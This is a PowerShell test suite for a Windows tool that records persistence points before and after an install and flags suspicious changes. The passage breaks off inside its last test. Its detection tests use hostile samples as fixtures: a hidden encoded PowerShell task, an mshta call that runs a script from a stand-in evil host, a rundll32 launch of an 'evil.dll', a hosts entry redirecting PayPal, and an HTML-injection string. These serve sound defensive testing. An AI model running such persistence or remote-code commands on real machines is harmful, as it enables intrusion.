# Runs all tests. No extra modules are needed: powershell -File tests\run.ps1
# -Live also changes this PC for a moment (startup entry, task, hosts line). Use it only on a throwaway machine.
# -Only and -Not choose tests by title (regular expressions), so that parts can run at the same time.
param([switch]$Live, [string]$Only = '', [string]$Not = '')
Set-StrictMode -Version 2
$ErrorActionPreference = 'Stop'
$tool = Join-Path $PSScriptRoot '..\residue.ps1'
. $tool

$script:Failures = 0
function Test([string]$title, [scriptblock]$body) {
    if ($title -notmatch $Only -or ($Not -and $title -match $Not)) { return }
    $clock = [Diagnostics.Stopwatch]::StartNew()
    try { & $body; Write-Host "ok    $title ($([int]$clock.Elapsed.TotalSeconds) s)" -ForegroundColor Green }
    catch { $script:Failures++; Write-Host "FAIL  $title`n      $($_.Exception.Message) (line $($_.InvocationInfo.ScriptLineNumber))" -ForegroundColor Red }
}
function Same($actual, $expected) { if ([string]$actual -cne [string]$expected) { throw "expected [$expected] but got [$actual]" } }
function True($value, [string]$message = 'expected something true') { if (-not $value) { throw $message } }

function Snap($items, $unread = @{}, $admin = $false) {
    # Goes through JSON, as real snapshots do.
    [pscustomobject]@{ format = 'residue-snapshot-1'; taken = 'now'; admin = $admin; areas = @($Areas.Keys); unread = [pscustomobject]$unread; skipped = [pscustomobject]@{}; items = @($items) } |
        ConvertTo-Json -Depth 6 | ConvertFrom-Json
}
$temp = Join-Path ([IO.Path]::GetTempPath()) "residue-test-$PID"
[void](New-Item -ItemType Directory -Path $temp)
$notepad = "$env:SystemRoot\System32\notepad.exe"

try {
    Test 'compare: finds added, removed and changed items' {
        $a = Snap @((New-Entry startup 'a' 'a' @{ command = 'x' }), (New-Entry startup 'b' 'b' @{ command = 'x' }), (New-Entry startup 'same' 'same' @{ command = 'x' }))
        $b = Snap @((New-Entry startup 'b' 'b' @{ command = 'X'; where = 'k' }), (New-Entry startup 'c' 'c' @{ command = 'x' }), (New-Entry startup 'same' 'same' @{ command = 'x' }))
        $changes = @(Compare-Snapshot $a $b)
        Same (($changes | ForEach-Object { "$($_.item.id)=$($_.change)" }) -join ' ') 'a=removed b=changed c=added'
        Same (($changes[1].fields | ForEach-Object field) -join ' ') 'command where'
    }
    Test 'compare: an unreadable area is reported, never shown as removed' {
        $a = Snap @((New-Entry defender 'Path\C:\x' 'C:\x' @{ kind = 'path' }))
        $r = New-Result $a (Snap @() @{ defender = 'needs administrator rights' })
        Same $r.findings.Count 0
        True ($r.warnings -match 'Skipped: Antivirus exception. This is normal')
        True ((New-Result $a (Snap @() @{ defender = 'service stopped.' })).warnings -match 'Could not read: Antivirus exception \(service stopped\)')
    }
    Test 'compare: unreadable services also hide drivers' {
        Same @(Compare-Snapshot (Snap @((New-Entry driver 'd' 'd' @{ start = 'boot' }))) (Snap @() @{ service = 'no' })).Count 0
    }
    Test 'compare: different administrator rights give a warning' {
        True ((New-Result (Snap @()) (Snap @() @{} $true)).warnings -match 'administrator')
    }
    Test 'program path: understands the ways Windows writes commands' {
        $cases = [ordered]@{
            '"C:\Program Files\A B\c.exe" /x'     = 'C:\Program Files\A B\c.exe'
            'C:\Program Files\A B\c.exe -k net'   = 'C:\Program Files\A B\c.exe'
            '\SystemRoot\System32\drivers\d.sys'  = "$env:SystemRoot\System32\drivers\d.sys"
            'system32\drivers\d.sys'              = "$env:SystemRoot\system32\drivers\d.sys"
            '\??\C:\x\d.sys'                      = 'C:\x\d.sys'
            '%SystemRoot%\system32\notepad.exe a' = "$env:SystemRoot\system32\notepad.exe"
            ''                                    = ''
        }
        foreach ($c in $cases.Keys) { True ((Get-ProgramPath $c) -ieq $cases[$c]) "$c became $(Get-ProgramPath $c)" }
        True ((Get-ProgramPath 'cmd /c dir') -like '*\System32\cmd.exe')
    }
    Test 'clues: a normal signed Windows program raises none' {
        Same @(Get-Clues (New-Entry startup 'n' 'n' @{ command = "`"$notepad`"" })).Count 0
        Same (Add-Explanation ([pscustomobject]@{ change = 'added'; fields = @(); item = New-Entry startup 'n' 'n' @{ command = $notepad } })).level 'notice'
    }
    Test 'clues: each suspicious sign is recognised' {
        $cases = @(
            @('startup', 'x', @{ command = 'C:\Users\a\AppData\Local\Temp\x.exe' }, 'temporary'),
            @('task', 'x', @{ command = 'powershell -w hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBi' }, 'encoded'),
            @('task', 'x', @{ command = 'mshta.exe https://evil.example/a' }, 'web address'),
            @('startup', 'x', @{ command = 'C:\ProgramData\svchost.exe' }, 'name of a Windows program'),
            @('service', 'x', @{ command = "$env:SystemRoot\System32\svchost.exe -k a"; library = 'C:\Users\Public\a.dll' }, 'temporary'),
            @('task', 'x', @{ command = $notepad; hidden = $true }, 'hidden'),
            @('extension', 'x', @{ forced = $true }, 'policy'),
            @('hosts', 'www.paypal.com', @{ address = '1.2.3.4' }, 'payment')
        )
        foreach ($c in $cases) { True ((Get-Clues (New-Entry $c[0] 'id' $c[1] $c[2])) -match $c[3]) "missed: $($c[3])" }
    }
    Test 'clues: harmless look-alikes raise none' {
        foreach ($i in (New-Entry startup 'e' 'e' @{ command = "$env:SystemRoot\explorer.exe" }), (New-Entry service 's' 's' @{ command = "$env:SystemRoot\System32\svchost.exe -k netsvcs" }),
            (New-Entry hosts 'h' 'reset.example' @{ address = '127.0.0.1' }), (New-Entry task 't' 't' @{ command = 'component {123}' })) {
            Same (@(Get-Clues $i) -join '|') ''
        }
    }
    Test 'clues: an unsigned program is pointed out' {
        $file = Join-Path $PSScriptRoot 'unsigned-sample.ps1'
        Set-Content -LiteralPath $file -Value '1'
        try { True ((Get-Clues (New-Entry startup 'u' 'u' @{ command = "`"$file`"" })) -match 'not signed') } finally { Remove-Item -LiteralPath $file }
    }
    Test 'publisher: shown for a signed program, but not for a tool that runs something else' {
        $explain = { param($command) (Add-Explanation ([pscustomobject]@{ change = 'added'; fields = @(); item = New-Entry startup 'n' 'n' @{ command = $command } })).publisher }
        True ((& $explain $notepad) -match 'Microsoft')
        Same (& $explain 'powershell.exe -File C:\x.ps1') ''
    }
    Test 'readers: scheduled task' {
        $t = ConvertFrom-TaskXml '\A\B' '<?xml version="1.0" encoding="UTF-16"?><Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Triggers><LogonTrigger/><TimeTrigger/></Triggers><Principals><Principal><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal></Principals><Settings><Hidden>true</Hidden></Settings><Actions><Exec><Command>C:\a b\c.exe</Command><Arguments>/q</Arguments></Exec></Actions></Task>'
        Same $t.name 'A\B'; Same $t.detail.command '"C:\a b\c.exe" /q'; Same $t.detail.triggers 'Logon, Time'
        Same "$($t.detail.account) $($t.detail.highest) $($t.detail.hidden) $($t.detail.enabled)" 'S-1-5-18 True True True'
    }
    Test 'readers: firewall rules, only active inbound ones that allow' {
        $rule = 'v2.30|Action=Allow|Active=TRUE|Dir=In|Protocol=6|LPort=80|LPort=443|App=C:\a.exe|Name=Web|'
        $r = ConvertFrom-FirewallRule 'id' $rule
        Same "$($r.name) $($r.detail.ports) $($r.detail.from) $($r.detail.command)" 'Web 80 anywhere C:\a.exe'
        foreach ($other in $rule.Replace('Allow', 'Block'), $rule.Replace('TRUE', 'FALSE'), $rule.Replace('=In', '=Out')) { True (-not (ConvertFrom-FirewallRule 'id' $other)) }
    }
    Test 'readers: hosts file' {
        $file = Join-Path $temp 'hosts'
        [IO.File]::WriteAllText($file, "# comment`r`n127.0.0.1 localhost`r`n  1.2.3.4`tBank.example www.bank.example # note`r`n`r`n")
        Same ((Read-Hosts $file | ForEach-Object id) -join ', ') 'localhost 127.0.0.1, bank.example 1.2.3.4, www.bank.example 1.2.3.4'
        Same @(Read-Hosts (Join-Path $temp 'missing')).Count 0
    }
    Test 'readers: browser extensions, including a broken one' {
        $root = Join-Path $temp 'Google\Chrome\User Data\Default\Extensions'
        foreach ($n in 'good', 'broken') { [void](New-Item -ItemType Directory -Path "$root\$n\1.0") }
        Set-Content "$root\good\1.0\manifest.json" '{"name":"Notes","permissions":["tabs",{"usb":1}],"host_permissions":["<all_urls>"]}'
        Set-Content "$root\broken\1.0\manifest.json" '{'
        $found = @(Read-Extension $temp $temp | Where-Object { $_.id -like 'Chrome\*' } | Sort-Object name)
        Same (($found | ForEach-Object name) -join ' ') 'broken Notes'
        Same $found[1].detail.permissions 'tabs, <all_urls>'
    }
    Test 'readers: startup folder shortcut' {
        $link = (New-Object -ComObject WScript.Shell).CreateShortcut("$temp\s.lnk"); $link.TargetPath = $notepad; $link.Arguments = '/a'; $link.Save()
        True ((Read-Startup @() @($temp) | Where-Object name -eq 's').detail.command -ieq "`"$notepad`" /a")
    }
    Test 'report: text from other programs cannot become HTML or terminal codes' {
        $bad = '<img src=x onerror=alert(1)>"' + [char]27 + '[31m'
        $r = New-Result (Snap @()) (Snap @((New-Entry startup $bad $bad @{ command = $bad })))
        $html = ConvertTo-Report $r
        True ($html -notmatch '<img') 'unescaped HTML'
        True (-not $html.Contains([string][char]27)) 'control character in report'
        True ($html -match '&lt;img')
    }
    Test 'report: every area has an explanation and a valid level' {
        foreach ($k in @($Readers.Keys) + 'driver', 'file') {
            foreach ($p in 'label', 'what', 'why', 'undo') { True $Areas[$k][$p] "$k has no $p" }
            True ($LevelNames.Contains($Areas[$k].level))
        }
    }
    Test 'command line: errors are clear and existing snapshots are kept' {
        $out = & $tool after -Folder $temp -Name nothing 6>&1 | Out-String
        True ($out -match 'Run .\\residue.cmd before first') $out
        Set-Content "$temp\kept-before.json" 'precious'
        $out = & $tool before -Folder $temp -Name kept 6>&1 | Out-String
        True ($out -match 'already exists') $out
        Same (Get-Content "$temp\kept-before.json") 'precious'
        $out = & $tool compare "$temp\kept-before.json" "$temp\kept-before.json" -Folder $temp 6>&1 | Out-String
        True ($out -match 'not a Residue snapshot') $out
    }
    Test 'this PC: a real snapshot reads the main areas and compares cleanly with itself' {
        $s = New-Snapshot
        foreach ($area in 'task', 'service', 'driver', 'cert', 'firewall', 'path', 'program', 'hijack', 'explorer', 'file') { True (@($s.items | Where-Object area -eq $area).Count) "nothing read for $area" }
        $copy = ConvertTo-Json $s -Depth 6 | ConvertFrom-Json
        Same @(Compare-Snapshot $copy $copy).Count 0
        Same @($s.items | Group-Object { "$($_.area)|$($_.id)" } | Where-Object { $_.Count -gt 1 -and $_.Name -notlike 'path|*' }).Count 0
    }
    $program = { param($n, $publisher, $dir) New-Entry program $n $n @{ publisher = $publisher; version = '1' } | Add-Member folder $dir -PassThru }
    $links = {
        param($items, $installer, $old = @())
        $after = Snap $items
        if ($installer) { $after | Add-Member installer ([pscustomobject]$installer) }
        New-Result (Snap $old) $after
    }
    Test 'links: by name, maker and folder' {
        $r = & $links @(
            (& $program 'Video Converter 4.1' 'Contoso Ltd' 'C:\Program Files\VC'),
            (New-Entry task 'a' 'VideoConverter\Sync' @{ command = 'C:\x\a.exe' }), (New-Entry service 'b' 'ContosoUpdater' @{ command = 'C:\x\b.exe' }),
            (New-Entry firewall 'c' 'odd' @{ command = 'c:\program files\vc\c.exe' }), (New-Entry path 'd' 'C:\Program Files\VC' @{ for = 'you' }))
        Same $r.program 'Video Converter 4.1'
        Same (($r.findings | Where-Object { -not $_.link } | ForEach-Object name) -join ', ') ''
    }
    Test 'links: background changes are kept apart' {
        $r = & $links @(
            (New-Entry task 'a' 'Microsoft\Windows\UpdateOrchestrator\Setup' @{ command = 'component {1}' }), (New-Entry service 'b' 'Video Card Service' @{ command = 'C:\x\v.exe' }),
            (New-Entry firewall 'c' 'odd' @{ command = 'C:\Program Files\VCOther\c.exe' }), (& $program 'Video Converter' 'Free Software Inc.' 'C:\Program Files\VC')
        ) @{ file = 'Setup_x64.exe'; product = ''; company = 'Microsoft Corporation'; signer = 'Microsoft Corporation' }
        Same (($r.findings | Where-Object link | ForEach-Object name) -join ', ') 'Video Converter'
        Same ((Get-Groups $r | ForEach-Object key) -join ' ') 'info other'
    }
    Test 'links: registry folder names and half-matching names do not count' {
        $r = & $links @(
            (New-Entry startup 'HKLM\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Run\Reader' 'Reader' @{ command = $notepad }),
            (New-Entry service 'VSInstaller' 'Visual Studio Installer' @{ command = $notepad }), (& $program 'Node.js' 'Node.js Foundation' ''), (& $program 'Visual Studio Code' '' ''))
        Same (($r.findings | Where-Object { -not $_.link } | ForEach-Object name) -join ', ') 'Reader, Visual Studio Installer'
    }
    Test 'links: a risky change without a link stays on top' {
        $r = & $links @((New-Entry defender 'd' 'C:\' @{ kind = 'path' })) @{ file = 'vlc-3.0.21-win64.exe'; product = 'VLC'; company = 'VideoLAN'; signer = '' }
        $groups = @(Get-Groups $r)
        Same "$($groups.Count) $($groups[0].key)" '1 high'
        True ((ConvertTo-Report $r) -match 'none found')
    }
    Test 'links: an automatic update is not mistaken for the installed program' {
        $r = & $links @(& $program 'Browser 131.0 (x64)' 'Fabrikam' '') $null @(& $program 'Browser 130.2 (x64)' 'Fabrikam' '')
        Same $r.program ''
    }
    Test 'links: nothing is separated when the program is unknown' {
        $r = & $links @(New-Entry startup 's' 's' @{ command = $notepad }) $null
        Same ((Get-Groups $r | ForEach-Object key) -join ' ') 'notice'
    }
    Test 'links: every finding appears in exactly one group' {
        $r = & $links @((New-Entry startup 's' 's' @{ command = $notepad }), (New-Entry path 'p' 'C:\q' @{ for = 'you' }), (New-Entry cert 'c' 'c' @{ store = 'x' }), (& $program 'Zed' 'Zed' '')) @{ file = 'zed.exe'; product = ''; company = ''; signer = '' }
        Same (@(Get-Groups $r | ForEach-Object findings).Count) $r.findings.Count
    }
    $swap = {
        param($path, $write)
        $entry = New-Entry startup 'x' 'My App' @{ command = "`"$path`" /start" }
        $a = Snap (@($entry) + @(Read-File $entry)); & $write; $script:Signers = @{}
        New-Result $a (Snap (@($entry) + @(Read-File $entry)))
    }
    Test 'files: a swapped file is found, also with the old size and date' {
        $f = "$temp\app.cmd"; [IO.File]::WriteAllText($f, 'echo one'); $date = [IO.File]::GetLastWriteTimeUtc($f)
        $r = & $swap $f { [IO.File]::WriteAllText($f, 'echo two'); [IO.File]::SetLastWriteTimeUtc($f, $date) }
        Same "$($r.findings.Count) $($r.findings[0].area) $($r.findings[0].change)" '1 file changed'
        Same $r.findings[0].uses[0] 'My App (starts when you sign in)'
        True ((ConvertTo-Report $r) -match 'used by: My App')
    }
    Test 'files: an untouched file is not reported' { Same (& $swap $notepad { }).findings.Count 0 }
    Test 'files: a change in the middle of a big file needs -Deep only if the date is forged' {
        $f = "$temp\big.exe"; $bytes = New-Object byte[] 400000; [IO.File]::WriteAllBytes($f, $bytes); $date = [IO.File]::GetLastWriteTimeUtc($f)
        $bytes[200000] = 1
        Same (& $swap $f { [IO.File]::WriteAllBytes($f, $bytes); [IO.File]::SetLastWriteTimeUtc($f, $date.AddSeconds(5)) }).findings.Count 1
        $bytes[200000] = 2
        $script:Deep = $true
        try { Same (& $swap $f { [IO.File]::WriteAllBytes($f, $bytes); [IO.File]::SetLastWriteTimeUtc($f, $date.AddSeconds(5)) }).findings.Count 1 } finally { $script:Deep = $false }
    }
    Test 'files: scripts and libraries inside commands are included' {
        $f = "$temp\my job.ps1"; [IO.File]::WriteAllText($f, '1')
        $found = @(Read-File (New-Entry task 't' 't' @{ command = "powershell.exe -File `"$f`"" }), (New-Entry service 's' 's' @{ command = '%SystemRoot%\System32\svchost.exe -k x'; library = '%SystemRoot%\System32\shell32.dll' }))
        Same (($found | ForEach-Object name | Sort-Object) -join ' ') 'my job.ps1 powershell.exe shell32.dll svchost.exe'
    }
    Test 'files: clues tell an update from a suspicious swap' {
        $clues = {
            param($old, $new)
            $x = New-Entry file 'c:\a\b.exe' 'b.exe' (@{ command = 'c:\a\b.exe'; size = 1; modified = 'x'; fingerprint = 'quick:1' } + $old)
            $y = New-Entry file 'c:\a\b.exe' 'b.exe' (@{ command = 'c:\a\b.exe'; size = 2; modified = 'y'; fingerprint = 'quick:2' } + $new)
            (New-Result (Snap $x) (Snap $y)).findings[0]
        }
        Same (& $clues @{ maker = 'Contoso'; version = '1.0' } @{ maker = 'Contoso'; version = '1.1' }).level 'notice'
        $f = & $clues @{ maker = 'Contoso'; version = '1.0' } @{ maker = ''; version = '1.0' }
        Same $f.level 'high'; Same $f.clues.Count 2
        True ((& $clues @{ maker = 'Contoso'; version = '1' } @{ maker = 'Fabrikam'; version = '2' }).clues[0] -match 'from Contoso to Fabrikam')
    }
    Test 'explorer: add-ons are read once each, with their library or command' {
        $base = "HKCU:\Software\ResidueTest-$PID"; $id = '{11111111-2222-3333-4444-555555555555}'
        $set = { param($path, $value, $n = '(default)') $key = "HKCU:\Software\ResidueTest-$PID\$path"; $k = [Microsoft.Win32.Registry]::CurrentUser.CreateSubKey($key.Substring(6)); $k.SetValue($(if ($n -eq '(default)') { '' } else { $n }), $value); $k.Close() }
        try {
            & $set '*\shellex\ContextMenuHandlers\Zip Tool' $id
            & $set 'Directory\shellex\ContextMenuHandlers\Zip Tool' $id
            & $set '*\shell\edit' 'Edit with &Tool'; & $set '*\shell\edit\command' "`"$notepad`" `"%1`""
            & $set 'Overlays\  Marks' $id
            & $set '*\shellex\ContextMenuHandlers\junk' 'not an id'
            $found = @(Read-Explorer @("HKCU\Software\ResidueTest-$PID") "HKCU\Software\ResidueTest-$PID\Overlays")
        } finally { Remove-Item -LiteralPath $base -Recurse -Force }
        Same (($found | ForEach-Object name) -join ', ') 'Zip Tool, Edit with Tool'
        Same $found[0].detail.where 'directory (context menu), files (context menu), icon marks'
        Same (Get-ProgramPath $found[1].detail.command) $notepad
    }
    Test 'explorer: a snapshot from an older version does not report every add-on as new' {
        $old = Snap @(); $old.PSObject.Properties.Remove('areas')
        $r = New-Result $old (Snap (New-Entry explorer 'x' 'x' @{ library = $notepad }))
        Same $r.findings.Count 0; True ($r.warnings -match 'File Explorer add-on \(this snapshot was made by an older version')
        Same (New-Result (Snap @()) (Snap (New-Entry explorer 'x' 'x' @{ library = $notepad }))).findings.Count 1
    }
    Test 'files: snapshots from older versions still compare' {
        $e = New-Entry startup 'x' 'x' @{ command = $notepad }
        Same (New-Result (Snap $e) (Snap (@($e) + @(Read-File $e)))).findings.Count 0
    }
    Test 'links: a new driver without a link keeps its place' {
        $r = & $links @(New-Entry driver 'wintun' 'wintun' @{ command = 'C:\x\w.sys' }) @{ file = 'vpn.msi'; product = 'Contoso VPN'; company = ''; signer = '' }
        Same ((Get-Groups $r | ForEach-Object key) -join ' ') 'notice'
    }
    $app = New-Entry program 'HKLM\app' 'Contoso Player' @{ version = '1'; publisher = 'Contoso' }
    $service = New-Entry service 'ContosoSvc' 'Contoso Player Service' @{ command = 'C:\Gone\svc.exe'; start = 'automatic' }
    $other = New-Entry startup 'other' 'Unrelated' @{ command = $notepad }
    $dns = { param($v) New-Entry dns 'eth' 'Ethernet' @{ servers = $v } }
    Test 'leftovers: keeps only what the install changed and is still so' {
        $r = New-Leftovers (Snap @(& $dns '1.1.1.1')) (Snap @($app, $service, $other, (& $dns '6.6.6.6'))) (Snap @($service, (& $dns '6.6.6.6')))
        Same (($r.findings | ForEach-Object { "$($_.name)=$($_.status)" } | Sort-Object) -join ', ') 'Contoso Player Service=still there, Ethernet=still changed'
        $s = $r.findings | Where-Object area -eq 'service'
        True ($s.note -match 'seems to be gone'); True ($s.undo -match 'Disabled'); True $s.link 'no link'
        Same $r.program 'Contoso Player'; Same @($r.warnings -match 'Still installed').Count 0
        $html = ConvertTo-Report $r
        True ($html -match '<h1>What Contoso Player left behind</h1>'); True ($html -match 'Background service, still there')
    }
    Test 'leftovers: a clean uninstall leaves nothing, and restored values do not count' {
        $r = New-Leftovers (Snap @(& $dns '1.1.1.1')) (Snap @($app, $service, (& $dns '6.6.6.6'))) (Snap @(& $dns '1.1.1.1'))
        Same $r.findings.Count 0; True ((ConvertTo-Report $r) -match 'No leftovers found')
    }
    Test 'leftovers: later additions count only with a link' {
        $later = New-Entry task '\ContosoPlayerUpdate' 'ContosoPlayerUpdate' @{ command = 'C:\Gone\u.exe' }
        $r = New-Leftovers (Snap @()) (Snap @($app)) (Snap @($later, $other))
        Same (($r.findings | ForEach-Object { "$($_.name)=$($_.status)" }) -join ', ') 'ContosoPlayerUpdate=appeared after the install'
    }
    Test 'leftovers: an updated program that is then removed is not reported as missing' {
        $newer = New-Entry program 'HKLM\app' 'Contoso Player' @{ version = '2'; publisher = 'Contoso' }
        Same (New-Leftovers (Snap @($app)) (Snap @($newer)) (Snap @())).findings.Count 0
    }
    Test 'leftovers: says so when the program is still installed' {
        True ((New-Leftovers (Snap @()) (Snap @($app)) (Snap @($app))).warnings[0] -match 'Still installed: Contoso Player')
    }
    Test 'leftovers: finds the program folder' {
        $dir = "$temp\Contoso Player"; [void](New-Item -ItemType Directory $dir); [IO.File]::WriteAllText("$dir\settings.ini", 'x')
        $located = New-Entry program 'HKLM\app2' 'Contoso Player' @{ version = '1' }; $located | Add-Member folder "$dir\"
        $f = (New-Leftovers (Snap @()) (Snap @($located)) (Snap @())).findings
        Same "$($f.Count) $($f[0].area) $($f[0].detail.files)" '1 folder 1'
        Remove-Item -LiteralPath $dir -Recurse
        Same (New-Leftovers (Snap @()) (Snap @($located)) (Snap @())).findings.Count 0
    }
    Test 'leftovers: picks the right install, and asks when it is unclear' {
        $dir = "$temp\left"; [void](New-Item -ItemType Directory $dir)
        $saved = $Folder, $First, $Name, $NameGiven
        try {
            $script:Folder = $dir; $script:NameGiven = $false; $script:First = ''
            $fails = { try { [void](Select-Install); 'no error' } catch { $_.Exception.Message } }
            True ((& $fails) -match 'no saved install')
            $at = Get-Date
            foreach ($n in 'vlc-20270101-100000', 'vlc-20270102-100000', 'steam-20270101-090000') {
                foreach ($part in 'before', 'after') { [IO.File]::WriteAllText("$dir\$n-$part.json", '{}'); [IO.File]::SetLastWriteTime("$dir\$n-$part.json", $at) }
                $at = $at.AddMinutes(1)
            }
            True ((& $fails) -match 'Say which install'); $script:First = 'VLC'
            Same (Select-Install) 'vlc-20270102-100000'; $script:First = 'nope'
            True ((& $fails) -match 'No saved install has "nope"')
        } finally { $script:Folder, $script:First, $script:Name, $script:NameGiven = $saved }
    }
    Test 'names: every line in names.txt is complete and careful' {
        $lines = @([IO.File]::ReadAllLines($NamesFile) | Where-Object { $_ -notmatch '^\s*(#|$)' })
        Same @(Get-KnownNames).Count $lines.Count
        $seen = @{}
        foreach ($k in Get-KnownNames) {
            $where = "$($k.area) $($k.name)"
            True ('service', 'driver', 'startup', 'task' -contains $k.area) "${where}: unknown area"
            True ($k.name.Trim('*').Length -ge 3 -and $k.maker.Length -ge 3) "${where}: name or maker is too short"
            True ($k.text -match '^[A-Z].{10,160}\.$') "${where}: write one or two short sentences"
            True ($k.text -notmatch '\b(safe|harmless|trusted|malware|virus)\b') "${where}: explain it, but do not judge it"
            True (-not $seen[$where]) "${where}: listed twice"; $seen[$where] = $true
        }
    }
    $signed = {
        param($area, $id, $name, $path, $state, $by, $library = '')
        $script:Signers[$path] = [pscustomobject]@{ state = $state; name = $by }
        $entry = New-Entry $area $id $name $(if ($library) { @{ command = '%SystemRoot%\System32\svchost.exe -k x'; library = $library } } else { @{ command = $path } })
        (New-Result (Snap @()) (Snap $entry)).findings[0]
    }
    Test 'names: explained only with the expected signature' {
        $f = & $signed service 'BITS' 'BITS' 'C:\n\1.dll' valid 'Microsoft Windows' 'C:\n\1.dll'
        True ($f.known -match '^Downloads updates'); Same $f.level 'notice'
        $f = & $signed service 'BITS' 'BITS' 'C:\n\2.dll' valid 'Fabrikam Inc.' 'C:\n\2.dll'
        Same $f.known ''; Same $f.level 'high'; True ($f.clues[0] -match 'name of a part of Windows, but its file is signed by Fabrikam Inc, not Microsoft')
        $f = & $signed service 'BITS' 'BITS' 'C:\n\3.dll' valid 'Microsoft Windows Hardware Compatibility Publisher' 'C:\n\3.dll'
        Same $f.known ''; Same $f.level 'high'
        Same (& $signed service 'BITS' 'BITS' 'C:\n\4.dll' none '' 'C:\n\4.dll').known ''
        Same (& $signed startup 'k' 'Steam' 'C:\n\5.exe' valid 'Fabrikam').level 'notice'
    }
    Test 'names: a Windows tool that runs something else is never explained' {
        $f = (New-Result (Snap @()) (Snap (New-Entry startup 'k' 'SecurityHealth' @{ command = "$env:SystemRoot\System32\rundll32.exe C:\x\evil.dll,Run" }))).findings[0]
        Same $f.known ''
        Same (New-Result (Snap @()) (Snap (New-Entry service 'BITS' 'BITS' @{ command = '%SystemRoot%\System32\svchost.exe -k x' }))).findings[0].known ''
    }
    Test 'names: shown in the report' {
        True ((ConvertTo-Report ([pscustomobject]@{ mode = 'changes'; before = 'a'; after = 'b'; program = ''; warnings = @(); findings = @(& $signed startup 'k' 'Steam' 'C:\n\6.exe' valid 'Valve Corp.') })) -match 'Opens Steam when you sign in\.</span>')
    }
    $people = { param($text) @(Get-PrivateNames $text) }
    Test 'share: replaces private details' {
        foreach ($c in @(
            @('C:\Users\Zora Quill\AppData\Local\x.exe', 'C:\Users\[user]\AppData\Local\x.exe'),
            @('"c:/users/zora/x.exe" /S', '"c:/users/[user]/x.exe" /S'),
            @('C:\Users\ZORAQU~1\x.exe', 'C:\Users\[user]\x.exe'),
            @('folder: C:\Users\Zora', 'folder: C:\Users\[user]'),
            @('C:\Users\Zora\Documents\Divorce papers\2026\a tool.exe /S /q', 'C:\Users\[user]\Documents\[folder]\a tool.exe /S /q'),
            @('C:\Users\Zora\OneDrive - Contoso Ltd\Plans\a.exe', 'C:\Users\[user]\OneDrive - [organisation]\[folder]\a.exe'),
            @('Task S-1-5-21-1326781838-1725453237-3268527573-1001Core', 'Task S-1-5-21-[hidden]Core'),
            @('mail zora.quill@example.com now', 'mail [email] now'),
            @('http://zora:hunter2@proxy.example:8080', 'http://[hidden]@proxy.example:8080'),
            @('a.exe --api-key abc123 /x', 'a.exe --api-key [hidden] /x'),
            @('a.exe /password="my dog" /x', 'a.exe /password=[hidden] /x'),
            @('\\ZORA-NAS\apps\a.exe', '\\[server]\apps\a.exe'))) { Same (Hide-Private $c[0] (& $people $c[0])) $c[1] }
    }
    Test 'share: keeps what a helper needs' {
        foreach ($text in 'C:\Users\Public\sync.ps1', '%SystemRoot%\System32\svchost.exe -k netsvcs', 'C:\Program Files\App\a.exe /S', 'HKLM\Software\Microsoft\Windows\CurrentVersion\Run',
            '\\.\root\subscription', 'powershell.exe -WindowStyle Hidden -File C:\x.ps1', '192.168.1.1, 8.8.8.8', 'version: 2.1') { Same (Hide-Private $text (& $people $text)) $text }
    }
    Test 'share: nothing about this PC or a name from a path is left anywhere' {
        $c = "C:\Users\Zora O'Quill\AppData\t.exe"; $me = "C:\Users\$env:USERNAME\a.exe"
        $r = New-Result (Snap @((New-Entry startup 'c' 'c' @{ command = 'x' }))) (Snap @((New-Entry startup 'c' 'c' @{ command = $me }),
            (New-Entry startup 'a' "Zora O'Quill's tool" @{ command = $c }), (New-Entry task 't' "Backup_$env:COMPUTERNAME" @{ command = "x.exe /for $env:USERNAME"; author = "$env:COMPUTERNAME\$env:USERNAME" }),
            (New-Entry startup 'q' 'Quiet will tool for Zora' @{ command = 'C:\q.exe' })))
        $text = ConvertTo-ShareText $r
        foreach ($name in 'Zora', "O'Quill", $env:COMPUTERNAME) { True ($text.IndexOf($name, [StringComparison]::OrdinalIgnoreCase) -lt 0) "left in the copy: a private name in $($text -split "`n" | Where-Object { $_ -match [regex]::Escape($name) })" }
        if ($CommonNames -notcontains $env:USERNAME) { True ($text.IndexOf($env:USERNAME, [StringComparison]::OrdinalIgnoreCase) -lt 0) 'the user name is left in the copy' }
        foreach ($wanted in "[user]'s tool", 'Quiet will tool for [user]', 'Backup_[PC]', 'Look closely|Worth knowing') { True ($text -match $(if ($wanted -like '*|*') { $wanted } else { [regex]::Escape($wanted) })) "missing: $wanted" }
    }
    Test 'share: is quick, because the window waits for it' {
        $clock = [Diagnostics.Stopwatch]::StartNew(); [void](Get-PrivateNames 'x'); True ($clock.Elapsed.TotalSeconds -lt 5) "took $($clock.Elapsed.TotalSeconds) s"
    }
    Test 'share: the command writes the copy from saved snapshots' {
        $dir = "$temp\share"; [void](New-Item -ItemType Directory $dir)
        Save-Text "$dir\zed-before.json" (Snap @() | ConvertTo-Json -Depth 6)
        Save-Text "$dir\zed-after.json" (Snap (New-Entry startup 'k' 'Zed' @{ command = 'C:\Users\Zora\z.exe' }) | ConvertTo-Json -Depth 6)
        $out = & $tool share zed -Folder $dir -NoOpen 6>&1 | Out-String
        True ($out -match 'zed-share\.txt'); $text = [IO.File]::ReadAllText("$dir\zed-share.txt")
        True ($text -match 'added: Zed' -and $text -match 'Users\\\[user\]\\z\.exe' -and $text -notmatch 'Zora')
        True ((& $tool share nothing -Folder $dir -NoOpen 6>&1 | Out-String) -match 'No saved install')
        [void](& $tool compare "$dir\zed-before.json" "$dir\zed-after.json" -Share -Folder $dir -NoOpen 6>&1)
        True (Test-Path "$dir\default-share.txt")
    }
    Test 'warnings: say when a gap is normal' {
        $s = Snap @(); $s.skipped = [pscustomobject]@{ service = 2 }
        True ((New-Result $s $s).warnings -match 'This is normal: Windows shows some of them only to administrators')
        $s.admin = $true; True ((New-Result $s $s).warnings -match 'could not be read: Background service\.$')
    }
    $level = { param($item) @((New-Check (Snap $item)).findings | Where-Object { $_.change -ne 'list' } | ForEach-Object level) -join ' ' }
    $hidden = { param($id, $command) New-Entry task $id $id.TrimStart('\') @{ command = $command; hidden = $true } }
    Test 'check: hidden tasks of Windows itself are not pointed out' {
        Same (& $level (& $hidden '\Microsoft\Windows\DiskDiagnostic\Resolver' '%windir%\system32\notepad.exe')) ''
